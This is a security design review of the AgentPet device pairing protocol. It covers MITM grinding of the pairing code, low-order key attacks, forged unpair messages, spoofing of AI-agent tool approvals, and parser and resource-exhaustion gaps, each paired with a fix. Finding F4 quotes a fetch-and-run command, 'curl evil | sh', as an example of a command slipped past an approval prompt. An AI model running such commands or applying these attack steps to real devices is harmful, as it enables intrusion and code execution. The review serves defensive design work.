# Security review B: AgentPet Device Protocol v1 (design review)

- **Spec:** `agentpet/docs/specs/2026-11-30-device-protocol.md` (draft, 2026-11-30, 424 lines). Line numbers below refer to that version.
- **Method:**
  - A `security-reviewer` agent (Opus) did a first pass.
  - The parent session then checked each finding against the spec text and adjusted the results. "Editor's notes" lists the changes.
  - The implementation was not used as evidence.
- **Counts:** 4 High, 7 Medium, 3 Low.

## 1. Summary verdict

**Acceptable for an opt-in LAN v1 only after the pairing flow is fixed (F1, F2, F5).**

The rest of the architecture is right:
- reading is open and changes are denied by default;
- the settings allowlist is small and harmless;
- the chat line is built from an allowlist, not by filtering;
- refusing any `Origin` header stops browsers;
- commands are signed with a per-session key and a strict counter.

The weak part is the one thing the spec relies on against active attackers. As written, the numeric-comparison pairing can be defeated by a LAN man-in-the-middle without the user noticing anything.

**Top 3 risks:**
1. **SAS grinding.** There is no commit/reveal step, and the host key is static, so a MITM can make both screens show the same code (F1).
2. **Unvalidated, unbound pairing transcript, and only one side confirms.** Low-order points are not rejected, `pair_ok` is unauthenticated, and the device stores K without its own user confirmation (F2, F5).
3. **Host→device control is unsigned.** A forged `unpaired` wipes K on demand (F3). The planned approvals feature would turn that into consent spoofing, which leads to command execution on the Mac (F4).

## 2. Findings

### F1. The SAS can be ground or precomputed because there is no commitment step (High, attacker 3; Critical once approvals ship)
- **Spec:**
  - §6, lines 140–143: `pair_request {pub}` → `pair_challenge {pub: <host X25519 public key>}` → `SAS = HKDF-SHA256(S, info="agentpet-pair-sas", 4 bytes) mod 1 000 000`.
  - §3, line 44: the host key is long-term ("stays the same across renames, IP changes and restarts").
- **Attack:**
  1. **Offline, before the attack.** `PK_H` is static and visible in any earlier pairing. The attacker generates about 14 M key pairs `m1` (coupon collector bound for 10^6 values), computes `SAS(X25519(m1, PK_H))` for each, and keeps one `m1` per code. This takes minutes on a laptop.
  2. The user opens "Pair new device". The real device sends `pair_request{PK_D}`, and the attacker intercepts it with ARP spoofing.
  3. The attacker answers the device with a random `m2` and computes `c = SAS(X25519(m2, PK_D))`.
  4. The attacker sends `pair_request{pub(m1[c])}` to the host. The Mac shows `c`, the device shows `c`, and the user clicks Allow.
  5. The attacker now holds the host's K, acting as the "device", and the device's K, acting as the "host". It is a permanent controller on the Mac and can impersonate the host to the device.

  Without the table, online grinding is about 10^6 X25519 operations, a few seconds on several cores, well inside the 60 s timeout.
- **Impact today:** controller rights cover only `select_pet`, `pet_tap` and four harmless settings, plus full control of what the device shows. That is why this is High, not Critical. It becomes Critical when `approval_decision` (§11.1) ships.
- **Fix:** adopt the Bluetooth LE Secure Connections numeric-comparison commitment.
  ```
  1 D→H pair_request {pub: PK_D}
  2 H→D pair_commit  {pub: PK_H, commit: C}       N_H = 16 CSPRNG bytes
        C = HMAC-SHA256(key=N_H, "agentpet-pair-commit-v1" || PK_H || PK_D)
  3 D→H pair_nonce   {nonce: N_D}                 N_D = 16 CSPRNG bytes, sent only after C is received
  4 H→D pair_reveal  {nonce: N_H}
  5 D recomputes C; on mismatch it aborts and shows "pairing failed".
  6 Both: SAS = u32be(HKDF-SHA256(IKM=S, salt=T, info="agentpet-pair-sas-v1", L=4)) mod 10^6,
     shown as 6 zero-padded digits (T: see F2).
  ```
  The host commits before it sees `N_D`, and the device reveals `N_D` before it sees `N_H`. A MITM therefore wins with probability 10^-6 per attempt, and each attempt costs one visible user prompt.

  This flow was checked in both orders: the attacker starting on the device side first, and on the host side first. In each order, one of the two SAS values is fixed before the attacker learns the nonce that determines the other.

### F2. Pairing keys and transcript are not validated or bound (High, attacker 3; depends on the crypto library)
- **Spec:**
  - Line 142: `S = X25519(own_priv, peer_pub)`, with no key validation.
  - Line 143: the SAS comes from S only.
  - Line 146: `{"type":"pair_ok","hostId":"…"}` and `K = HKDF-SHA256(S, info="agentpet-pair-key", 32 bytes)`, with no salt and no transcript.
- **Attack (low-order point):**
  1. The MITM replaces both public keys with a low-order point, for example 32 zero bytes.
  2. Both sides compute S = 0³², so both show the same SAS, with no grinding needed.
  3. K = HKDF(0³², "agentpet-pair-key") is a constant the attacker knows.

  *Uncertainty:* whether this works depends on the library. CryptoKit likely throws. Whether ESP-IDF/mbedTLS rejects an all-zero output depends on the API used. This was not verified, and the spec must not leave it to chance.
- **Attack (`pair_ok` substitution):** `pair_ok.hostId` is unauthenticated. A MITM rewrites it, so the device stores a wrong identity. Its later reconnects then fail, or follow a hostId the attacker advertises.
- **Fix:**
  - "Implementations MUST reject a peer public key that is not exactly 32 bytes and MUST abort if the X25519 output is all zeros (RFC 7748 §6.1)."
  - `T = SHA-256("agentpet-pair-v1" || PK_D || PK_H || N_D || N_H || u8(len(deviceId)) || deviceId)`. Use `salt = T` for both the SAS and K.
  - "The device computes `hostId = hex(SHA-256(PK_H)[0..8])` itself and aborts if `pair_ok.hostId` differs."
  - `pair_ok` also carries `confirm = HMAC-SHA256(K, "agentpet-pair-ok-v1" || T)`. This is key confirmation, not MITM protection.

### F3. An unsigned host→device `unpaired` lets an attacker wipe K and force re-pairing (Medium, attacker 3; also attacker 2 with TCP injection)
- **Spec:**
  - Lines 65–66: "host→device data is not signed in v1".
  - Line 162: "the host sends `{"type":"unpaired"}`".
  - Line 166: "on `unpaired` … the device deletes K and the stored `hostId`".
- **Attack:**
  1. The attacker injects `{"type":"unpaired"}` into a paired device's TCP stream.
  2. The device deletes K and drops back to unpaired.
  3. The user re-pairs, which is exactly the moment F1 and F2 can be exploited.

  The attack can be repeated at will and leaves no trace on the Mac.
- **Severity:** on its own, a persistent DoS. It is mainly a way to set up F1. Reviewer A rated it High; this review rates it Medium, because once F1 is fixed it is only DoS.
- **Fix:**
  - Split the session key by direction: `K_d2h = HKDF(K, salt=challenge||nonce, info="agentpet-session-d2h-v1")` and `K_h2d = HKDF(…, info="agentpet-session-h2d-v1")`.
  - `unpaired` carries `hctr` and `mac = HMAC(K_h2d, …)`, in the same scheme as §6.1.
  - "A device deletes K only on a valid signed `unpaired`, a user action on the device, or a factory reset."
  - "If `auth` fails because the host has forgotten K, the device shows 'Pairing removed on host. Re-pair?' and deletes K only after the user confirms."

### F4. The planned approvals feature runs over an unsigned, cleartext channel, so consent spoofing leads to code execution on the Mac (High, attacker 3; also attacker 4)
- **Spec:**
  - §11, lines 381–386: `approval {requestId, sessionAgent, tool, summary}` goes host → device; `approval_decision {requestId, decision}` "maps to AgentPet's existing `resolveApproval`".
  - Line 185 already lists `approval_decision` as a signed command.
  - Line 65: host→device is unsigned.
  - Line 175: "Anyone who can read the device's storage can act as that device".
- **Attack:**
  1. The agent asks to approve `Bash: curl evil | sh`.
  2. The MITM rewrites `tool` and `summary` to read `Read README.md`.
  3. The user presses allow on the knob. The device signs a valid `approval_decision{requestId, allow}`, and the host runs the real command.

  Separately, the `summary` is readable by anyone on the LAN. A K read from unencrypted flash (attacker 4) also grants approval rights.
- **Fix (gating rule for v1.x):**
  - "`approvals` MUST NOT be offered until host→device messages are authenticated (the F3 mechanism) and the transport is confidential (v2)."
  - "`approval_decision` carries `contentHash = SHA-256(requestId || tool || summary)` as displayed. The host rejects the decision if the hash differs from what it sent."
  - "Approval rights are a separate per-device opt-in, off by default, offered only to devices that declare encrypted key storage."

### F5. The device stores K without confirming on the device (Medium, attacker 3; attacker 2 via a fake host)
- **Spec:**
  - Line 145: "The device shows the same code and waits."
  - Line 146: on Allow "the host sends `pair_ok` … Both store K".
  - Lines 48–49: an unpaired device "takes the first one".
- **Attack:**
  1. A MITM produces mismatching codes, and the user correctly clicks **Deny** on the Mac.
  2. The attacker still sends `pair_ok` to the device. The device stores the K it shares with the attacker, and from then on treats the attacker as its verified host. The attacker passes the §6 step-6 `auth_ok` check.
  3. Alternatively, an unpaired device auto-selects a fake Bonjour host, which "pairs" with it and never shows a prompt on the Mac.

  Impact today: false content shown on the device as verified, plus denial of service against the real host. With approvals, the attacker would receive the user's decisions.
- **Fix:**
  - "A device with an input control MUST ask the user to confirm the code on the device before it stores K (both sides confirm, as in BLE numeric comparison)."
  - "Display-only devices get one-sided assurance. The spec says so, and the host UI labels them 'not verified on device'."

### F6. The host trusts device-declared caps, which allows unauthenticated resource exhaustion (Medium, attacker 2 or 6)
- **Spec:**
  - Line 99: `sprite`, `thumb`, `maxPackBytes`.
  - Line 108: "the host scales to them".
  - Line 109: "the host thins frames to fit".
  - Line 319: "The host converts it on demand".
  - Line 126: viewers may `request_asset`.
- **Attack:**
  1. A viewer, which needs no pairing, sends `hello` with `sprite: 8192, maxPackBytes: 2147483647`.
  2. It then requests the pack for every pet, within the limit of 20 messages/s.
  3. A pack at that size is 64 frames of 8192² RGB565, about 8.6 GB. Across 8 connections, AgentPet stalls or is killed by the system.
- **Fix:**
  - "The host clamps caps: display w/h ≤ 2048; `sprite` 16–512; `thumb` 16–128; `maxPackBytes` ≤ 4 MiB; `chatLineBytes` 16–256; at most 8 `lang` and 16 `features` entries. Out-of-range values are clamped, not rejected."
  - "Conversions run on one global serial queue with a bounded LRU cache keyed by (petId, format, sprite, maxPackBytes). At most 1 conversion is queued per device; beyond that the host answers `rate_limited`."

### F7. Connection and pairing slots can be exhausted (Medium, attacker 2)
- **Spec:**
  - Line 54: "at most 8 devices, 2 per IP address".
  - Lines 69–70: role `none` connections still connect.
  - Lines 132–133: "one pairing at a time; at most 3 attempts per IP address per pairing window".
- **Attack:**
  1. The attacker adds 4 IP aliases, which is trivial on a LAN, and holds all 8 slots with viewer or `none` connections that answer pings. Paired devices are locked out.
  2. During a pairing window, the attacker opens a new request each time the previous one times out (60 s), and keeps the single pairing slot busy. Rotating IPs bypasses the per-IP cap.
- **Fix:**
  - "Role `none` connections that are not pairing are closed after 10 s."
  - "At most 4 unauthenticated connections."
  - "When the host is full, a connection that authenticates as controller evicts the oldest unauthenticated one."
  - "Pairing attempts are limited to 3 per window across all IPs. A `pair_request` arriving while another is pending aborts both and shows a warning on the Mac."

### F8. The pairing dialog can be raced and spoofed (Medium, attacker 2)
- **Spec:**
  - Line 144: "Pair 'Desk Knob'? Code 482 913".
  - Line 82: `name` is free UTF-8 of up to 32 bytes.
  - Line 132: "one pairing at a time".
- **Attack:**
  1. During the window, the attacker sends `pair_request` first, with `name:"Desk Knob"`. Bidi-override or newline characters could also reshape the dialog text.
  2. The real knob is refused because only one pairing runs at a time, so it shows no code.
  3. The user sees the expected name and clicks Allow without checking the device, and the attacker becomes a controller.

  This relies on user inattention. The protocol, however, gives the user no signal that something is wrong.
- **Fix:**
  - "The host strips C0/C1 control characters, U+202A–202E and U+2066–2069 from `name`, and also shows `deviceId` and the IP address."
  - "The dialog says: 'Allow only if the same code is on the device's screen'."
  - "A second `pair_request` during a pending one aborts both" (as in F7).
  - "Re-pairing an already paired `deviceId` says 'replaces existing pairing'."

### F9. Activity metadata goes to unpaired viewers by default, and the host is linkable across networks (Medium, privacy, attacker 2)
- **Spec:**
  - Line 17: "A device on the network can *view*". Line 85: `viewer` is the default role.
  - Line 206: `agents[{kind,state,project}]`.
  - Line 207: `tokensToday`, `days[14]`, `streak`.
  - Line 76: `"host":"Daniel's MacBook"`.
  - Lines 42–45: TXT `hostId`, stable "across renames, IP changes and restarts".
- **Attack:** any device on the same café Wi-Fi connects without pairing. It learns:
  - the owner's name, from the computer name;
  - which AI tools they use, and when (`kind`/`state` timing);
  - 14 days of token volume;
  - project names, if sharing is on (line 206 sends `project` to viewers as well).

  The stable `hostId` in mDNS lets a passive observer recognise the same Mac across networks. This is limited to Macs where the user turned the bridge on (line 58), but it is still more than §2's privacy principle suggests.
- **Fix:**
  - "Project names, `tokensToday`, `days[]` and `agents[].kind` are sent only to controllers."
  - "The Bonjour instance name and `welcome.host` default to a user-editable 'AgentPet', not the ComputerName."
  - Optional: drop `hostId` from TXT, so paired devices identify the host by `auth_ok`; or make "Only paired devices" the default when the network changes.

### F10. The asset and chunk format is too loose for safe parsing (Medium, attacker 5; also attacker 3, because host→device data is unsigned)
- **Spec:** lines 303–328. The specific gaps:
  - line 312: "Frame table, nframes × {u32 offset, u32 length}", with no base stated for `offset`;
  - line 310: `u8 fps`, which can be 0;
  - line 322: `u32 total`, and `id_len (≤ 23), id` with no character set;
  - no rule that a device rejects `total > maxPackBytes`;
  - no maximum size for host→device JSON.

  Line 328 ("Verify … the full RLE before use. Treat all host data as untrusted") states the right principle, but not the checks.
- **Why attacker 3 matters:** host→device data is unsigned (line 65). A LAN MITM can therefore answer a legitimate `request_asset` with a crafted blob. Line 327 ("accept offset 0 only for something it requested") does not stop this.
- **Attacks a loose implementation would allow:**
  - `fps` or `animationSpeed` of 0 → division by zero;
  - `offset + length` wraps around u32 → out-of-bounds read;
  - `total` = 4 GB → huge allocation before any check;
  - a literal run longer than the remaining bytes → overread;
  - an `id` such as `../x` → path traversal, if an implementation uses the id in a cache path (an implementation choice, not stated in the spec);
  - a 1 MB `pets` JSON message → heap exhaustion.
- **Fix (normative validator):**
  ```
  chunk: frame_len ≥ 28+id_len; version==1; kind∈{1,2} and == the requested kind;
         id ~ ^p[0-9a-f]{16}$ ; hash ~ ^[0-9a-f]{16}$ ;
         total ≤ caps.assets.maxPackBytes (thumb: ≤ 2*thumb²+16), checked before allocating;
         offset == bytes_received; offset+payload_len ≤ total (64-bit math);
         total/hash/id constant within a transfer
  APK1:  w==h==caps.assets.sprite; nclips==7; 1 ≤ nframes ≤ 64;
         12 + 28 + 8*nframes ≤ blob_len; offsets count from the blob start;
         off ≥ end of frame table; off+len ≤ blob_len (64-bit math);
         each clip: 1 ≤ fps ≤ 30, count ≥ 1, first+count ≤ nframes
  RLE:   per run: n ≥ 1; a literal run needs 2n bytes remaining; running sum ≤ w*h;
         at the end sum == w*h and all frame bytes are consumed
  JSON:  a device MAY close the session on a host message > 16 KiB;
         clamp durationMs ≤ 10000 and animationSpeed to 1–30
  ```

### F11. The canonical JSON for MACs is not reproducible across Swift and C (Medium, interoperability that can turn into weakened verification)
- **Spec:**
  - Line 188: `HMAC-SHA256(K_s, ctr|type|canonical body)`.
  - Line 194: "the message without `ctr` and `mac`, keys sorted, no whitespace, UTF-8".
- **Problem:** the spec leaves open:
  - how `ctr` is encoded;
  - whether `|` is a literal byte;
  - why `type` appears twice (it is also inside the body);
  - the sort order (UTF-16 or bytes);
  - escaping (Swift `JSONEncoder` escapes `/` by default, cJSON does not);
  - number formatting;
  - whether nested objects are sorted;
  - how duplicate keys are handled.

  v1 messages are ASCII and flat, so v1 probably interoperates by accident. Future string fields will not. The likely result is that implementers relax verification to make it work. A parse differential on duplicate keys can also create a gap between what was verified and what is executed.
- **Fix:** sign the raw bytes and don't canonicalise:
  ```
  {"type":"signed","ctr":42,"body":"<exact JSON text of the command>",
   "mac": b64(HMAC-SHA256(K_d2h, "agentpet-cmd-v1" 0x00 u64be(ctr) 0x00 utf8(body)))}
  ```
  The host verifies the MAC in constant time before it parses `body`. It then parses `body`, rejects duplicate keys, and rejects any `type` outside the signed set.

### F12. Reconnect auth is under-bound, and hostId spoofing causes DoS (Low, attacker 2 or 3)
- **Spec:**
  - Line 153: the device MAC covers `"dev|"+challenge+"|"+deviceId`; `nonce` is outside it.
  - Line 154: the host MAC is `HMAC-SHA256(K,"host|"+nonce)` and does not cover the challenge.
  - Line 46: a paired device connects to whoever advertises its stored `hostId` (TXT is free text, so anyone can advertise any hostId).
- **Attack:**
  1. A spoofed Bonjour answer with the right `hostId` wins the race each time. The device fails `auth_ok` and backs off, so it never reaches the real host.
  2. If a device ever repeats a `nonce` (for example, generated before the RNG is ready), a recorded `auth_ok` replays against a fake host.

  The session key already binds challenge and nonce, so commands are not at risk. This is DoS and hardening.
- **Fix:**
  - "`challenge` and `nonce` are 16 CSPRNG bytes each, base64 without padding."
  - `mac_d = HMAC(K, "agentpet-auth-dev-v1" | challenge | nonce | deviceId | hostId)`.
  - `mac_h = HMAC(K, "agentpet-auth-host-v1" | challenge | nonce | deviceId | hostId)`.
  - "On auth failure the device tries the other addresses or instances advertising that hostId before backing off."

### F13. FNV-1a 64 is used where integrity is implied (Low, attacker 3)
- **Spec:**
  - Line 316: "16 lowercase hex digits of FNV-1a 64 over the blob".
  - Lines 317–318: devices "keep their cached copy until a different non-empty hash arrives".
- **Attack:** FNV collisions are cheap to construct.
  1. While positioned as a MITM, the attacker delivers different art that has the legitimate hash.
  2. The device caches it under the real hash. After the attack ends, the real host keeps announcing the same hash, so the device keeps showing the attacker's art.
- **Fix:** "The asset hash is SHA-256 truncated to 16 bytes, as 32 hex characters (`char[32]` in the chunk header)." The ESP32-S3 has a hardware SHA engine. Otherwise, state explicitly: "the hash is a cache key, not an integrity check".

### F14. Key storage details are missing (Low, attacker 4)
- **Spec:** lines 172–180 ("kept in the macOS Keychain"; "on ESP32, NVS encryption with flash encryption").
- **Problem:** the spec does not pin down the storage attributes:
  - Keychain accessibility and synchronisation are unspecified. With iCloud Keychain sync, the host key could appear on a second Mac, and two hosts would claim the same `hostId`.
  - ESP32 flash encryption in development mode still allows the flash to be read back.
- **Fix:**
  - "Keychain items use `kSecAttrAccessibleAfterFirstUnlockThisDeviceOnly` and `kSecAttrSynchronizable = false`."
  - "On ESP32: flash encryption in release mode, Secure Boot v2, NVS encryption keyed from an eFuse HMAC key, and JTAG disabled."
  - "The host's device list shows each device's last-seen time and IP address, so a lost device can be identified and unpaired."
  - "A device-initiated unpair while the host is offline deletes K locally. The stale host entry is harmless and is removed on the next failed auth or by the user."

## 3. Ambiguities to resolve

1. `hello` has an `"auth":{…}?` field (line 75) that is never defined; §6 uses a separate `auth` message. Remove the field or define it.
2. The role in `welcome` for a paired device before `auth`, and whether `pets`, `settings`, `care` and `state` are sent before `auth_ok`. Recommended: role `none`, and no data until auth.
3. The encoding of challenge, nonce, public keys and MACs: standard or URL-safe base64, padding, and whether MACs may be truncated.
4. Whether `challenge|nonce` in the HKDF salt is string concatenation with `|` or raw bytes.
5. The HKDF salt for the SAS and K (empty today), the byte order of the 4 SAS bytes, and zero-padding of the displayed code.
6. Whether the device's pairing key pair is ephemeral or static.
7. What happens on auth failure (error, close, or downgrade to viewer), and how many `auth` attempts one connection gets.
8. Whether `hello`, `auth` or `pair_request` may be repeated within one session. Recommended: `hello` and `auth` exactly once, otherwise close.
9. Two live connections claiming the same `deviceId`. Recommended: the newer one must authenticate before the older one is dropped.
10. Whether "3 attempts per IP" counts requests or prompts (see F7: make it a global count).
11. Whether the 4 KiB limit applies to the reassembled WebSocket message; the largest frame the host accepts before buffering; whether binary frames from devices are rejected; and whether going over 20/s means drop or close.
12. The maximum size of host→device JSON messages.
13. Type strictness for `set_setting`. Some decoders (e.g. `JSONSerialization` with `NSNumber`) read `1` as `true`. State: "bool is JSON `true`/`false` only; int is an integer without fraction or exponent".
14. Line 232 ("unknown setting key or value → `bad_request`") versus principle 3 ("unknown means ignore"). State which one applies to commands.
15. The range of `ctr` (JSON numbers are exact only up to 2^53) and what happens on overflow.
16. Re-pairing an already paired `deviceId`: replace the old pairing or reject.
17. `id_len ≤ 23` versus the fixed 17-character pet id format (line 214).
18. The base of frame offsets, and whether `w`/`h` must equal the requested canvas size.
19. Bounds for `reaction.durationMs`, wrap-around of `seq`, and whether `seq` resets per session.

## 4. Things that are fine (keep them)

- **No `Origin` header (line 53).** Browsers always send `Origin` on a WebSocket handshake, including `null`, so this defeats cross-site WebSocket and DNS-rebinding attacks from a web page (attacker 1). Spell it out as "any `Origin` value, including `null`".
- **Chat line from an allowlist, not a filter (lines 35–38).** Agent text cannot reach the wire through it.
- **Role table and settings allowlist (lines 123–128, 253–263).** Every device→host message was checked against the table. There is no path from viewer or `none` to controller except `auth` and pairing. The four settings are harmless, and the list of things a device can never change is explicit.
- **Pairing window (lines 130–136).** It is gated by the user on the Mac, runs one at a time, and shows no prompt outside the window. Only the slot handling needs tightening (F7).
- **Session key and counter (§6.1).** Assuming a 128-bit random challenge:
  - `K_s` from HKDF(K, challenge|nonce) gives each connection a fresh key;
  - the strict per-session counter stops replay and reordering within a session and across sessions;
  - the `dev|`/`host|` prefixes prevent reflection;
  - a MITM relaying `auth` gains nothing, because commands still need `K_s`;
  - closing the session after 3 MAC failures is reasonable.
- **Device-side asset principles (lines 327–328).** Accepting only requested transfers, verifying before use and treating host data as untrusted are the right principles. F10 only makes them exact.
- **Other good choices:** pet ids are hashed (line 214); the `hello` timeout and message limits exist; the listener rebinds only after `cancelled`; keys stay in the Keychain and are never logged; and the spec is honest that v1 has no confidentiality.
- **6 digits (about 2^-20 per attempt)** matches BLE numeric comparison and is enough once F1 is fixed.

## 5. Comparison with established patterns

| Pattern | What it does differently | Fit for AgentPet |
|---|---|---|
| **BLE LE Secure Connections, numeric comparison** | Same idea (ECDH plus a 6-digit code), but adds the nonce commit/reveal, includes both public keys and nonces in the code, confirms on both sides, and rejects invalid points. | **Adopt.** The fixes for F1, F2 and F5 amount to this. It is the smallest change that makes pairing sound. |
| **HomeKit (HAP)** | Pairing with SRP and a setup code (a PAKE), long-term Ed25519 identities, then pair-verify with ephemeral X25519 signed by the long-term keys, and ChaCha20-Poly1305 for all traffic afterwards. | Too heavy for v1, and it needs code entry, which a knob or e-ink device can't do well. Its pair-verify-then-encrypt shape is a good model for v2. |
| **Matter PASE / CASE** | SPAKE2+ with a passcode, then certificate-based CASE sessions. | Overkill: it needs a passcode entered on the commissioner and a certificate infrastructure. Not recommended. |
| **WebSocket over TLS with TOFU pinning** | Confidentiality and integrity in both directions, which closes F3, F4, F9 (content) and F10 (MITM blobs) at once. | Good for v2, but TOFU alone has no first-use MITM protection. Better: keep the fixed SAS pairing and either (a) include the host's TLS public key hash in transcript T and pin it, or (b) use K as a TLS 1.3 PSK (mbedTLS supports PSK; Network.framework has `sec_protocol_options_add_pre_shared_key`, but TLS 1.3 PSK behaviour there was not verified). |

**Recommendation:**
- **v1:** BLE-style pairing (F1, F2, F5), direction-split session keys with signed `unpaired` (F3), and the parser rules (F10).
- **v2:** TLS bound to the pairing, before approvals ship (F4).

## 6. Cryptographic parameters table

| Item | Spec today | Should pin down | Status |
|---|---|---|---|
| Host long-term X25519 key | in Keychain (lines 50, 173) | 32-byte raw encoding; ThisDeviceOnly; not synchronisable | partly missing |
| hostId | first 8 bytes of SHA-256(pub), hex (line 44) | the device computes it from PK_H in the transcript | verification missing |
| Device pairing key | X25519, base64 (line 140) | ephemeral; 32 bytes; base64 variant | missing |
| Peer key validation | none | 32 bytes; reject all-zero X25519 output (RFC 7748 §6.1) | **missing** |
| N_H, N_D | none | 16 CSPRNG bytes each | **missing** |
| Commitment C | none | HMAC-SHA256(N_H, "agentpet-pair-commit-v1"‖PK_H‖PK_D) | **missing** |
| Transcript T | none | SHA-256("agentpet-pair-v1"‖PK_D‖PK_H‖N_D‖N_H‖len‖deviceId) | **missing** |
| SAS | HKDF(S, info="agentpet-pair-sas", 4) mod 10^6 (line 143) | salt=T; info "…-v1"; u32 big-endian; 6 zero-padded digits | salt, byte order and padding missing |
| K | HKDF(S, info="agentpet-pair-key", 32) (line 146) | salt=T; info "…-v1" | salt missing |
| pair_ok confirm | none | HMAC(K, "agentpet-pair-ok-v1"‖T) | missing |
| challenge | "random" (line 152) | 16 CSPRNG bytes, base64 without padding | length and encoding missing |
| nonce | "…" (line 153) | 16 CSPRNG bytes, base64 without padding; covered by both MACs | missing |
| Device auth MAC | HMAC(K, "dev\|"+challenge+"\|"+deviceId) | add nonce and hostId; versioned label | partial |
| Host auth MAC | HMAC(K, "host\|"+nonce) | add challenge, deviceId and hostId; versioned label | partial |
| Session key | HKDF(K, salt=challenge\|nonce, info="agentpet-session", 32) (line 191) | split into d2h and h2d keys; salt as raw bytes | direction split and salt encoding missing |
| ctr | starts at 1, strictly increasing (line 193) | u64, ≤ 2^53 in JSON; separate host counter `hctr` | partial |
| Command MAC | HMAC(K_s, ctr\|type\|canonical body) (line 188) | over the raw body bytes (F11); full 32 bytes; constant-time compare | ill-defined |
| Asset hash | FNV-1a 64 (line 316) | SHA-256 truncated to 128 bits, or declared non-security | weak |
| Pet id | "p" + FNV-1a 64 hex (line 214) | fine as an identifier; the device validates the format | OK |

## Editor's notes (parent verification pass)

- **Every finding was checked against the spec text, and each one cites a line that exists.** No finding was removed.
- **Severity changes:**
  - **F1, Critical → High.** With today's controller rights (pet selection, taps, four cosmetic settings) the impact is limited. It is marked Critical once approvals ship.
  - **F3, High → Medium.** It is DoS on its own and a way to set up F1, not an independent compromise.
  - **F10** gains attacker 3 as well, because host→device data is unsigned (line 65).
- **F1's commit/reveal fix** was traced in both attacker orderings and holds.
- **F2's low-order attack** depends on the crypto library and was not tested. **F10's path-traversal case** depends on an implementation choice. Both are flagged in place.
- **Section 5 (comparison)** was added by the parent, because the first pass didn't cover brief question 11.
